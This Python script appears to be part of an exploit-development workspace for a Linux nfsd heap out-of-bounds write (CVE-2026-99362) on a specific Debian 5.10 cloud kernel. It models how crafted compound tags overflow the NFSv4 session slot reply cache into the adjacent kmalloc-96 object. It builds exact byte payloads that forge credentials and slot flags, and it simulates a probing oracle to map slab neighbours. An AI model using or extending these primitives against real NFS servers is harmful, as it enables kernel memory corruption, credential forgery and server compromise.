#!/usr/bin/env python3
"""marker_atlas.py -- final, verified statement of the nfsd4_slot OOB
"marker discovery" protocol for CVE-2026-99362 on
5.10.0-46-cloud-amd64 (Debian 5.10.262-1).

Offline: no VM, no socket, no tracked-file edits.  This file reconciles the
model (experiments/freemodel_agent.py, which assumed an L=0 marker and a
seqid=0 oracle) with the measurements in experiments/aimed_inst1_facts.log,
experiments/aimed_inst1_marker.log and experiments/inst1-perm-*.log.

Facts taken from the shipped binaries:
  * fs/nfsd/nfs4state.c  nfsd4_sequence / check_slot_seqid / same_creds /
                         nfsd4_store_cache_entry / nfsd4_replay_cache_entry
  * fs/nfsd/nfs4xdr.c    nfsd4_encode_operation / nfsd4_encode_sequence
  * fs/nfsd/nfs4proc.c   nfsd4_proc_compound
  * include/linux/nfs4.h NFS4ERR_REP_TOO_BIG_TO_CACHE = 10067 (not 10073,
                         not CONN_NOT_BOUND: that is 10055)
  * nfsd.ko              nfsd4_sequence @0x35d60, nfsd4_sequence_done @0x36460,
                         nfsd4_encode_operation @0x2d240
                         (the disassembly sets the cachethis failure status to
                          the little-endian immediate 0x53270000 = 10067)

Run: python3 experiments/marker_atlas.py [--perms N] [--json]
"""
import argparse
import json
import random
import struct

# ---------------------------------------------------------------------------
# geometry / protocol constants (measured)
# ---------------------------------------------------------------------------
SLOT_SIZE   = 96
PER_PAGE    = 42
SL_DATA_OFF = 0x47          # nfsd4_slot.sl_data[]; sizeof(slot)=72, stride 96
FREEPTR_OFF = 0x30          # SLUB kmalloc-96: ALIGN_DOWN(96/2,8)
MAXRESP     = 100           # maxresp_cached used by every measurement
SLACK       = 0             # AUTH_NULL and AUTH_UNIX both leave rq_auth_slack 0

FLAG_INUSE     = 0x01
FLAG_CACHETHIS = 0x02
FLAG_INIT      = 0x04
FLAG_CACHED    = 0x08
FLAG_ARMED     = 0x0E       # CACHETHIS|INIT|CACHED

NFS_OK            = 0
NFSErr_SEQ_MISORDERED = 10063
NFSErr_REP_TOO_BIG    = 10066
NFSErr_REP_TOO_BIG_TO_CACHE = 10067   # <-- the real value; 10073 is wrong
NFSErr_JUKEBOX        = 10008
NFSErr_SEQ_FALSE_RETRY = 10076
NFSErr_CONN_NOT_BOUND  = 10055        # <-- not 10067

MARKSEQ = 0x00532700        # sl_seqid written into Succ(w) by an L=21..56 mark
GROUP_INFO = 0xFFFFFE0000000008       # cpu_entry_area group_info, ngroups==0


def align4(n):
    return (n + 3) & ~3


# ---------------------------------------------------------------------------
# 1. corrected reply-length formula
# ---------------------------------------------------------------------------
def regime(L):
    """0 clean (no cache), 2 op-body reserve fails, 3 op-header reserve fails."""
    A = align4(L)
    P = 36 + A                      # 24 RPC hdr + status + taglen + tag/pad + opcnt
    if P + 8 + 36 <= MAXRESP - SLACK:
        return 0
    if P + 8 <= MAXRESP - SLACK:
        return 2
    return 3


def reply_len(L):
    """Number of reply bytes nfsd4_store_cache_entry copies to sl_data.

    clean : data_offset == buf->len           -> 0
    body  : xdr_truncate_encode(44+align4(L)) -> 44+align4(L)
    header: no op header written              -> 36+align4(L)
    """
    r = regime(L)
    A = align4(L)
    return 0 if r == 0 else (44 + A if r == 2 else 36 + A)


def reply_status(L):
    """cstate->status, i.e. both the compound status and the truncated op
    status (regime 2) / 0 (regime 3)."""
    r = regime(L)
    return 0 if r == 0 or r == 3 else NFSErr_REP_TOO_BIG_TO_CACHE


def reply_prefix(L, tag, status=None):
    if status is None:
        status = reply_status(L)
    A = align4(L)
    p = (struct.pack(">IIIIII", 0x5A5A0001, 1, 0, 0, 0, 0)   # RPC accepted reply
         + struct.pack(">I", status)                        # compound status
         + struct.pack(">I", L)                             # taglen (not padded)
         + tag + b"\x00" * (-L % 4)                         # tag + pad
         + struct.pack(">I", 1))                            # numres/opcnt
    if regime(L) == 2:
        p += struct.pack(">I", 53) + struct.pack(">I", status)  # opnum, status
    return p


def byte_map(L, tag):
    """list of (object, offset, byte).  object 0 = writer w (base w+0x47),
    1 = Succ(w) (base w+0x60), 2 = Succ(Succ(w))."""
    p = b"" if regime(L) == 0 else reply_prefix(L, tag)
    out = []
    for i, b in enumerate(p):
        obj, off = divmod(SL_DATA_OFF + i, SLOT_SIZE)
        out.append((obj, off, b))
    return out


def succ_bytes(L, tag):
    return {off: b for obj, off, b in byte_map(L, tag) if obj == 1}


FIELDS = {0x00: "sl_seqid", 0x04: "sl_status", 0x08: "cr_uid",
          0x0C: "cr_gid", 0x10: "cr_group_info", 0x18: "cr_flavor",
          0x20: "cr_raw_principal", 0x28: "cr_principal",
          0x30: "cr_targ_princ", 0x38: "cr_gss_mech",
          0x40: "sl_datalen", 0x44: "sl_opcnt", 0x46: "sl_flags",
          0x47: "sl_data[]"}


def field(m, off):
    return m.get(off)


def u32(m, off):
    return struct.unpack("<I", bytes(m[off + i] for i in range(4)))[0]


def u64(m, off):
    return struct.unpack("<Q", bytes(m[off + i] for i in range(8)))[0]


# ---------------------------------------------------------------------------
# 2. tags (exact bytes)
# ---------------------------------------------------------------------------
def mark_tag(L=21, uid=0xFFFFFFFE, gid=0xFFFFFFFE, gi=GROUP_INFO):
    """Discovery mark.  L=21..28.  uid/gid=0xFFFFFFFE is a measured choice:
    it makes same_creds() fail on uid_eq without touching group_info.  The
    principals (0x20..0x2F) are unavoidably garbage at these lengths."""
    t = bytearray(L)
    struct.pack_into("<I", t, 1, uid)
    struct.pack_into("<I", t, 5, gid)
    struct.pack_into("<Q", t, 9, gi)
    return bytes(t)


def arm_tag(datalen=4096, gi=GROUP_INFO):
    """L=64 arm: zero principals, matching AUTH_NULL uid/gid/gi, datalen,
    opcnt=1, flags=0x0E.  sl_seqid becomes 0 (reply status 0)."""
    t = bytearray(64)
    struct.pack_into("<I", t, 1, 0xFFFFFFFF)
    struct.pack_into("<I", t, 5, 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, gi)
    struct.pack_into("<I", t, 57, datalen)
    struct.pack_into("<H", t, 61, 1)
    t[63] = FLAG_ARMED
    return bytes(t)


def polish_tag(gi=GROUP_INFO):
    """Optional L=42 step used by the measured arm: re-forges the cred and
    turns sl_seqid into 0x00532700 while leaving 0x40..0x46 alone."""
    t = bytearray(42)
    t[0] = 0xFA
    struct.pack_into("<I", t, 1, 0xFFFFFFFF)
    struct.pack_into("<I", t, 5, 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, gi)
    return bytes(t)


# ---------------------------------------------------------------------------
# 3. sequence-state checks (5.10.262 source, verified in the .ko)
# ---------------------------------------------------------------------------
def check_slot_seqid(seqid, slot_seqid, inuse):
    if inuse:
        return NFSErr_JUKEBOX if seqid == slot_seqid else NFSErr_SEQ_MISORDERED
    if seqid == (slot_seqid + 1) & 0xFFFFFFFF:
        return "FRESH"
    if seqid == slot_seqid:
        return "REPLAY"
    return NFSErr_SEQ_MISORDERED


def probe_outcome(seqid, slot):
    """slot = dict(seqid, flags, opcnt, cred=('uid','gid','gi','principal'));
    returns the exact wire status of SEQUENCE(slot, seqid, cachethis=1)."""
    st = check_slot_seqid(seqid, slot["seqid"], bool(slot["flags"] & FLAG_INUSE))
    if st == NFSErr_JUKEBOX or st == NFSErr_SEQ_MISORDERED:
        return st
    if st == "FRESH":
        return NFS_OK
    # replay branch
    if not (slot["flags"] & FLAG_INIT):
        return NFSErr_SEQ_MISORDERED
    if not (slot["flags"] & FLAG_CACHETHIS):      # probe always cachethis=1
        return NFSErr_SEQ_FALSE_RETRY
    if slot["opcnt"] < 1 and not slot["status"]:
        return NFSErr_SEQ_FALSE_RETRY
    if slot["opcnt"] > 1:
        return NFSErr_SEQ_FALSE_RETRY
    if not creds_match(("FFFFFFFF", "FFFFFFFF", "gi0", None), slot["cred"]):
        return NFSErr_SEQ_FALSE_RETRY
    return slot["status"]                          # replay, forged dl


def creds_match(a, b):
    """AUTH_NULL == (uid 0xffffffff, gid 0xffffffff, gi ngroups 0, principal
    NULL).  same_creds() compares is_gss, uid, gid, groups_equal, principal."""
    return a[0] == b[0] and a[1] == b[1] and a[2] == b[2] and a[3] == b[3]


# ---------------------------------------------------------------------------
# 4. model check against the measured logs
# ---------------------------------------------------------------------------
def check_facts():
    f = {}

    # regimes / lengths
    assert [regime(L) for L in (0, 20, 21, 24, 28, 40, 56, 57, 64)] == \
           [0, 0, 2, 2, 2, 2, 2, 3, 3]
    assert [reply_len(L) for L in (0, 20, 21, 24, 28, 40, 56, 57, 64)] == \
           [0, 0, 68, 68, 72, 84, 100, 96, 100]
    assert reply_len(84) == 120 and reply_len(85) == 124 and reply_len(128) == 164
    f["lengths"] = {str(L): reply_len(L) for L in
                    (0, 20, 21, 24, 28, 29, 40, 56, 57, 64, 84, 85, 128)}
    f["regimes"] = {"clean": "L<=20", "body": "21..56", "header": "57..128"}

    # L=21: A=24, N=68, Succ 0..0x2A, measured with tag 0xA0.. (status 10067)
    tpat21 = bytes((0xA0 + i) & 0xFF for i in range(21))
    m21 = succ_bytes(21, tpat21)
    assert sorted(m21) == list(range(0x2B))
    assert bytes(m21[o] for o in range(3)) == b"\x00\x27\x53"   # 10067 >> 8
    assert u32(m21, 0x00) == 0x00532700
    assert u32(m21, 0x04) == 0xA0150000                          # tag[0]<<24 | 21<<16
    assert m21[0x07] == 0xA0 and m21[0x1B] == 0xB4
    assert m21[0x22] == 0x01 and m21[0x26] == 0x35 and m21[0x2A] == 0x53
    f["L21"] = dict(N=68, succ_max="0x2a", seqid="0x00532700",
                    status="0xa0150000")

    # L=28: A=28, N=72, Succ 0..0x2E; freepointer 0x30 untouched
    m28 = succ_bytes(28, bytes(28))
    assert sorted(m28) == list(range(0x2F))
    assert FREEPTR_OFF not in m28
    assert u32(m28, 0x00) == 0x00532700
    assert u32(m28, 0x04) == 0x001C0000
    f["L28"] = dict(N=72, succ_max="0x2e", touches_freeptr=False,
                    seqid="0x00532700", status="0x001c0000")

    # L=64: A=64, N=100, Succ 0..0x4A, status 0, seqid 0
    m64 = succ_bytes(64, bytes((0xA0 + i) & 0xFF for i in range(64)))
    assert sorted(m64) == list(range(0x4B))
    assert u32(m64, 0x00) == 0
    assert u32(m64, 0x04) == 0xA0400000
    assert m64[0x46] == 0xDF and m64[0x4A] == 0x01
    f["L64"] = dict(N=100, succ_max="0x4a", seqid=0,
                    status="0xa0400000 (tag[0]=0xa0); 0x00400000 for tag[0]=0",
                    flags="tag[63]", tail="0x47..0x4a = numres")

    # free-chunk safety window
    safe = [L for L in range(21, 40) if FREEPTR_OFF not in succ_bytes(L, bytes(L))]
    assert safe == list(range(21, 29)), safe
    f["freeptr_safe"] = [21, 28]
    f["freeptr_unsafe_first"] = 29

    # arm tag map
    ma = succ_bytes(64, arm_tag())
    assert u32(ma, 0x00) == 0 and u32(ma, 0x04) == 0x00400000
    assert u32(ma, 0x08) == 0xFFFFFFFF and u32(ma, 0x0C) == 0xFFFFFFFF
    assert u64(ma, 0x10) == GROUP_INFO
    assert u32(ma, 0x40) == 4096
    assert struct.unpack("<H", bytes(ma[o] for o in (0x44, 0x45)))[0] == 1
    assert ma[0x46] == FLAG_ARMED
    assert all(ma[o] == 0 for o in range(0x20, 0x40))
    f["arm"] = dict(seqid=0, status="0x00400000", datalen=4096, opcnt=1,
                    flags="0x0e", principals="0")

    # exact tags
    f["tags"] = dict(mark21=mark_tag().hex(), arm64=arm_tag().hex(),
                     polish42=polish_tag().hex())

    # the two refusals
    assert check_slot_seqid(2, MARKSEQ, 0) == NFSErr_SEQ_MISORDERED
    assert check_slot_seqid(2, MARKSEQ, 1) == NFSErr_SEQ_MISORDERED
    assert check_slot_seqid(MARKSEQ, MARKSEQ, 0) == "REPLAY"
    assert check_slot_seqid(MARKSEQ + 1, MARKSEQ, 0) == "FRESH"
    # probe outcomes
    marked = dict(seqid=MARKSEQ, flags=FLAG_ARMED, opcnt=1, status=10067,
                  cred=("FFFFFFFE", "FFFFFFFE", "gi0", "garbage"))
    clean = dict(seqid=1, flags=FLAG_ARMED, opcnt=1, status=0,
                 cred=("FFFFFFFF", "FFFFFFFF", "gi0", None))
    armed = dict(seqid=0, flags=FLAG_ARMED, opcnt=1, status=0x00400000,
                 cred=("FFFFFFFF", "FFFFFFFF", "gi0", None))
    f["oracle"] = dict(
        marked_seq_MARKSEQ=probe_outcome(MARKSEQ, marked),
        marked_seq_0=probe_outcome(0, marked),
        clean_seq_MARKSEQ=probe_outcome(MARKSEQ, clean),
        armed_seq_0=probe_outcome(0, armed),
        armed_seq_MARKSEQ=probe_outcome(MARKSEQ, armed),
        armed_seq_plus1=probe_outcome(1, armed),
    )
    assert f["oracle"]["marked_seq_MARKSEQ"] == NFSErr_SEQ_FALSE_RETRY
    assert f["oracle"]["marked_seq_0"] == NFSErr_SEQ_MISORDERED
    assert f["oracle"]["clean_seq_MARKSEQ"] == NFSErr_SEQ_MISORDERED
    assert f["oracle"]["armed_seq_0"] == 0x00400000
    assert f["oracle"]["armed_seq_MARKSEQ"] == NFSErr_SEQ_MISORDERED
    return f


# ---------------------------------------------------------------------------
# 5. schedule model
# ---------------------------------------------------------------------------
def make_page(rng, nslots=42, foreign=0.0):
    """Slot index -> offset.  A fresh kmalloc-96 slab page has 42 objects;
    allocation order (slot index) is a random permutation of offsets.  With
    foreign>0 some offsets are live foreign objects, so our slots do not fill
    the page; succ is None across a hole."""
    offsets = list(range(PER_PAGE))
    rng.shuffle(offsets)
    if foreign <= 0.0:
        slots = offsets[:nslots]
        foreign_offsets = set()
    else:
        foreign_offsets = set(rng.sample(offsets, int(PER_PAGE * foreign)))
        slots = [o for o in offsets if o not in foreign_offsets][:nslots]
    at = {off: i for i, off in enumerate(slots)}
    succ = {}
    for i, off in enumerate(slots):
        succ[i] = at.get(off + 1) if off + 1 < PER_PAGE else None
    return dict(slots=slots, at=at, succ=succ, foreign=foreign_offsets)


def index_order(page):
    """Naive fixed-seqid=2 marker in ascending slot index.  Returns
    (edges, lost, marks, probes)."""
    marked, edges, lost = set(), {}, []
    marks = probes = 0
    for w in range(len(page["slots"])):
        if w in marked:
            lost.append(w)
            edges[w] = None
            continue
        marks += 1
        probes += len(page["slots"])          # exhaustive sweep
        k = page["succ"][w]
        edges[w] = k
        if k is not None:
            marked.add(k)
    return edges, lost, marks, probes


def desc_order(page, optimize=True):
    """Descending physical address (== descending offset).  No writer can
    have been marked when its turn comes (its only marker is at offset-0x60,
    processed later).  Returns (edges, marks, probes)."""
    order = sorted(range(len(page["slots"])), key=lambda i: -page["slots"][i])
    marked, edges = set(), {}
    marks = probes = 0
    assigned = set()
    n = len(page["slots"])
    for w in order:
        assert w not in marked
        marks += 1
        k = page["succ"][w]
        edges[w] = k
        unassigned = n - len(assigned)
        if k is None:
            probes += unassigned               # scan everything, no hit
        else:
            probes += (unassigned + 1) // 2    # random order, stop at first hit
            marked.add(k)
            assigned.add(k)
    return edges, marks, probes


def first_pair(page, max_attempts=42):
    """Bootstrap: mark writers one by one until the first hit.  Failed marks
    hit free/slack, never a slot, so no writer is ever lost and the first
    successful writer is pristine."""
    order = list(range(len(page["slots"])))
    attempts = probes = 0
    for w in order[:max_attempts]:
        attempts += 1
        probes += len(page["slots"])          # exhaustive sweep
        k = page["succ"][w]
        if k is not None:
            return w, k, attempts, probes
    return None, None, attempts, probes


def summarize(perms=500, seed=20261127):
    rng = random.Random(seed)
    out = {}
    for label, foreign in (("full", 0.0), ("sparse5", 5.0 / 42)):
        idx_lost = idx_edges = idx_req = 0
        desc_edges = desc_req = 0
        fp_att = fp_req = fp_miss = 0
        for _ in range(perms):
            p = make_page(rng, 42, foreign)
            e, lost, m, pr = index_order(p)
            idx_lost += len(lost)
            idx_edges += sum(v is not None for v in e.values())
            idx_req += m + pr
            e2, m2, pr2 = desc_order(p)
            desc_edges += sum(v is not None for v in e2.values())
            desc_req += m2 + pr2
            w, k, a, q = first_pair(p)
            fp_att += a
            fp_req += q + (2 if w is not None else 0)   # + arm + replay
            fp_miss += (w is None)
        out[label] = dict(
            slots=42,
            index_mean_lost=idx_lost / perms,
            index_mean_edges=idx_edges / perms,
            index_mean_requests=idx_req / perms,
            desc_mean_edges=desc_edges / perms,
            desc_mean_requests=desc_req / perms,
            firstpair_mean_marks=fp_att / perms,
            firstpair_mean_requests=fp_req / perms,
            firstpair_failures=fp_miss,
        )
    out["exhaustive_formula"] = 42 * 43
    out["prime"] = 42
    return out


# ---------------------------------------------------------------------------
# 6. main
# ---------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--perms", type=int, default=500)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    facts = check_facts()
    sim = summarize(args.perms)

    if not args.json:
        print("=" * 78)
        print("CORRECTED REPLY-LENGTH LAW  (M=maxresp_cached=%d, slack=%d)"
              % (MAXRESP, SLACK))
        print("  P(L) = 36 + align4(L)   (24 RPC hdr + 4 status + 4 taglen + tag/pad + 4 numres)")
        print("  L<=20     P+8+36<=M  -> data_offset=buf->len, sl_datalen=0 (NO COPY)")
        print("  21<=L<=56 P+8<=M     -> op-header written, SEQ body reserve fails,")
        print("                          xdr_truncate_encode(44+align4(L)), status 10067")
        print("  L>=57     P+8>M      -> op-header reserve fails, no op written,")
        print("                          sl_datalen=36+align4(L), status 0")
        print()
        for L in (20, 21, 24, 28, 40, 56, 57, 64, 84, 85, 128):
            print("  L=%3d regime=%d N=%3d  status=%5d"
                  % (L, regime(L), reply_len(L), reply_status(L)))
        print()
        print("MEASURED MAPS")
        for L, tag in ((21, bytes((0xA0 + i) & 0xFF for i in range(21))),
                       (28, bytes(28)),
                       (64, bytes((0xA0 + i) & 0xFF for i in range(64)))):
            m = succ_bytes(L, tag)
            print("  L=%d N=%d Succ 0x00..0x%02X  sl_seqid=%#010x sl_status=%#010x"
                  "  touch0x30=%s touch0x40=%s touch0x46=%s"
                  % (L, reply_len(L), max(m), u32(m, 0), u32(m, 4),
                     FREEPTR_OFF in m, 0x40 in m, 0x46 in m))
        print()
        print("ORACLE  SEQ(k, 0x00532700, cachethis=1, AUTH_NULL)")
        for k, v in facts["oracle"].items():
            print("  %-22s -> %s" % (k, v))
        print()
        print("TAGS")
        for k, v in facts["tags"].items():
            print("  %-9s %s" % (k, v))
        print()
        print("SCHEDULE MODEL (%d random pages)" % args.perms)
        for label in ("full", "sparse5"):
            v = sim[label]
            print("  %-8s index: lost %.1f edges %.1f req %.1f | desc: edges %.1f"
                  " req %.1f | first-pair: marks %.2f req %.1f fail %d"
                  % (label, v["index_mean_lost"], v["index_mean_edges"],
                     v["index_mean_requests"], v["desc_mean_edges"],
                     v["desc_mean_requests"], v["firstpair_mean_marks"],
                     v["firstpair_mean_requests"], v["firstpair_failures"]))
        print("  exhaustive map = 42 marks + 42*42 probes = %d (+%d prime)"
              % (sim["exhaustive_formula"], sim["prime"]))

    print("JSON " + json.dumps(dict(facts=facts, sim=sim), indent=1))


if __name__ == "__main__":
    main()
